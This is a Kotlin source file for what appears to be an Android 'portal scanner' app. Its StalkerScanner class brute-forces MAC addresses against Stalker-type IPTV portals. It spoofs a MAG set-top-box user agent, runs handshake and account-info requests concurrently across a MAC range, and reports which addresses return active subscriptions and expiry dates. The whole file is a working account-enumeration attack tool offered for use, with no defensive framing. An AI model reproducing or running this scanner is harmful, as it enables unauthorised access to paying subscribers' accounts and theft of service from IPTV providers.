package com.example.portalscanner

import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.awaitAll
import kotlinx.coroutines.coroutineScope
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicInteger

data class ScanResult(
    val mac: String,
    val valid: Boolean,
    val expires: String,
    val info: String
)

class StalkerScanner {
    private val client = OkHttpClient.Builder()
        .connectTimeout(8, TimeUnit.SECONDS)
        .readTimeout(8, TimeUnit.SECONDS)
        .retryOnConnectionFailure(false)
        .build()

    private val magUa = "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3"

    private fun portalBase(portal: String): String {
        var p = portal.trim().trimEnd('/')
        if (!p.endsWith("/c", ignoreCase = true)) p += "/c"
        return p
    }

    private fun hexToMac(prefix: String, n: Int): String {
        val s = n.toString(16).padStart(6, '0').uppercase()
        return "$prefix:${s.substring(0, 2)}:${s.substring(2, 4)}:${s.substring(4, 6)}"
    }

    suspend fun checkOne(portal: String, mac: String): ScanResult = withContext(Dispatchers.IO) {
        val base = portalBase(portal)
        try {
            val handshakeUrl = "$base/portal.php?type=stb&action=handshake&token=&JsHttpRequest=1-xml"
            val req1 = Request.Builder()
                .url(handshakeUrl)
                .header("User-Agent", magUa)
                .header("Cookie", "mac=$mac; stb_lang=en; timezone=Europe/London")
                .header("Referer", "$base/")
                .build()

            client.newCall(req1).execute().use { resp1 ->
                val body1 = resp1.body?.string() ?: ""
                val token = try {
                    JSONObject(body1).optJSONObject("js")?.optString("token") ?: ""
                } catch (e: Exception) { "" }

                if (token.isEmpty()) {
                    return@withContext ScanResult(mac, false, "", "handshake failed")
                }

                val infoUrl = "$base/portal.php?type=account_info&action=get_main_info&JsHttpRequest=1-xml"
                val req2 = Request.Builder()
                    .url(infoUrl)
                    .header("User-Agent", magUa)
                    .header("Cookie", "mac=$mac; stb_lang=en; timezone=Europe/London")
                    .header("Authorization", "Bearer $token")
                    .build()

                client.newCall(req2).execute().use { resp2 ->
                    val body2 = resp2.body?.string() ?: ""
                    val js = try {
                        val parsed = JSONObject(body2).opt("js")
                        when {
                            parsed is JSONObject -> parsed
                            parsed is org.json.JSONArray && parsed.length() > 0 -> parsed.getJSONObject(0)
                            else -> JSONObject()
                        }
                    } catch (e: Exception) { JSONObject() }

                    val endDate = js.optString("end_date", "")
                    val valid = endDate.isNotEmpty() || js.has("mac") || js.has("id") || js.has("phone")

                    ScanResult(mac, valid, endDate, if (valid) "active" else "inactive")
                }
            }
        } catch (e: Exception) {
            ScanResult(mac, false, "", "timeout/error")
        }
    }

    suspend fun scanRange(
        portal: String,
        prefix: String,
        startHex: Int,
        endHex: Int,
        concurrency: Int,
        delayMs: Long,
        onProgress: (tested: Int, total: Int, percent: Int, currentMac: String) -> Unit,
        onValidFound: (ScanResult) -> Unit,
        isPaused: () -> Boolean,
        isCancelled: () -> Boolean
    ) = coroutineScope {
        val total = endHex - startHex + 1
        val counter = AtomicInteger(startHex)
        val tested = AtomicInteger(0)

        val workers = List(concurrency) {
            async(Dispatchers.IO) {
                while (!isCancelled()) {
                    while (isPaused() && !isCancelled()) {
                        delay(150)
                    }
                    if (isCancelled()) break

                    val n = counter.getAndIncrement()
                    if (n > endHex) break

                    val mac = hexToMac(prefix, n)
                    val result = checkOne(portal, mac)
                    val done = tested.incrementAndGet()
                    val pct = ((done.toDouble() / total) * 100).toInt()

                    withContext(Dispatchers.Main) {
                        onProgress(done, total, pct, mac)
                        if (result.valid) onValidFound(result)
                    }
                    if (delayMs > 0) delay(delayMs)
                }
            }
        }
        workers.awaitAll()
    }
}
